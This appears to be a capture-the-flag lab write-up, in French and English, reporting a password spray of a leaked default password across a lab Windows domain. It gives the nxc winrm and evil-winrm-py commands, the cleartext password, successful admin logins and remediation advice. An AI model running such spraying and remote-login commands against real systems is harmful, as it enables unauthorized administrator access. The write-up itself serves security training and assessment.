---
subtitle: Instructions unclear
Type of vulnerabilities: Password Spraying (Default Password Reuse), T1110.003
author: Menoret Titouan, Hamet Hugo
---
## Executive Summary

Le mot de passe par défaut découvert dans Dangerous services a été pulvérisé (password spray) sur l'ensemble des comptes du domaine. Deux comptes nouvellement créés n'avaient jamais changé ce mot de passe, offrant un accès administrateur immédiat sur deux machines distinctes.

## Investigation & Technical Analysis

### Technical Incident Overview

Réutilisation du mot de passe par défaut trouvé sur le partage `HUB` pour tenter une authentification en masse sur l'ensemble des comptes du domaine.

### Scope & Methodology

> **Prerequisite :**  
> -> Having solved [Dangerous services](Dangerous%20services.md)  
> -> Having solved [A verbose description](A%20verbose%20description.md)

Outils utilisés : `nxc winrm`, `evil-winrm-py`.

### Attack Chain & Detailed Findings

After retrieving the password 'F3nR1rS3c!' during the investigation for Dangerous services, we tried to authenticate with it on all users (spraying [T1110.003](https://attack.mitre.org/techniques/T1110/003/)) using the list of users that we got in A verbose description flag:

```
nxc winrm "10.42.0.0/24" -u users.txt -p 'F3nR1rS3c!'
```

We obtained 2 positive authentication:

```
WINRM 10.42.0.157 5985 SIRIUS [+] HOUNDLABS.EPI\d.folt:F3nR1rS3c! (admin)
WINRM 10.42.0.102 5985 ARGOS [+] HOUNDLABS.EPI\a.nozer:F3nR1rS3c! (admin)
```

`a.nozer`is used in the flag called [Shadowy technique](Shadowy%20technique.md) and [Catastrophic failure](Catastrophic%20failure.md)
For this flag we focused on `d.folt:F3nR1rS3c!`

Using `evil-winrm-py` we authenticate ourselves as `d.folt` and cat the flag

```
evil-winrm-py --ip 10.42.0.157 -u d.folt -p 'F3nR1rS3c!'
cat ../Desktop/flag3.txt
```

### Root Cause Analysis

Mot de passe par défaut (`F3nR1rS3c!`, exposé dans Dangerous services) attribué aux nouveaux comptes sans obligation de changement à la première connexion, ce qui a permis une authentification en masse réussie sur plusieurs comptes administrateurs.

### Indicators of Compromise

- Comptes compromis : `d.folt` (exploité), `a.nozer` (positif, non exploité)
- Hôtes : `SIRIUS` (10.42.0.157), `ARGOS` (10.42.0.102)
- Mot de passe réutilisé : `F3nR1rS3c!`

## Impact Analysis

CVSS estimé : critical (AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H) 9.9 — compromission simultanée de deux comptes administrateurs sur des hôtes distincts à partir d'un seul mot de passe.

## Remediation & Recommendations

- Forcer le changement de mot de passe à la première connexion.
- Avoir des mots de passes de première connexion individuels.
- Ne pas partager des infos sensible du type dans un document partagé.

## Appendices

Pour les commandes complètes : voir blocs ci-dessus.
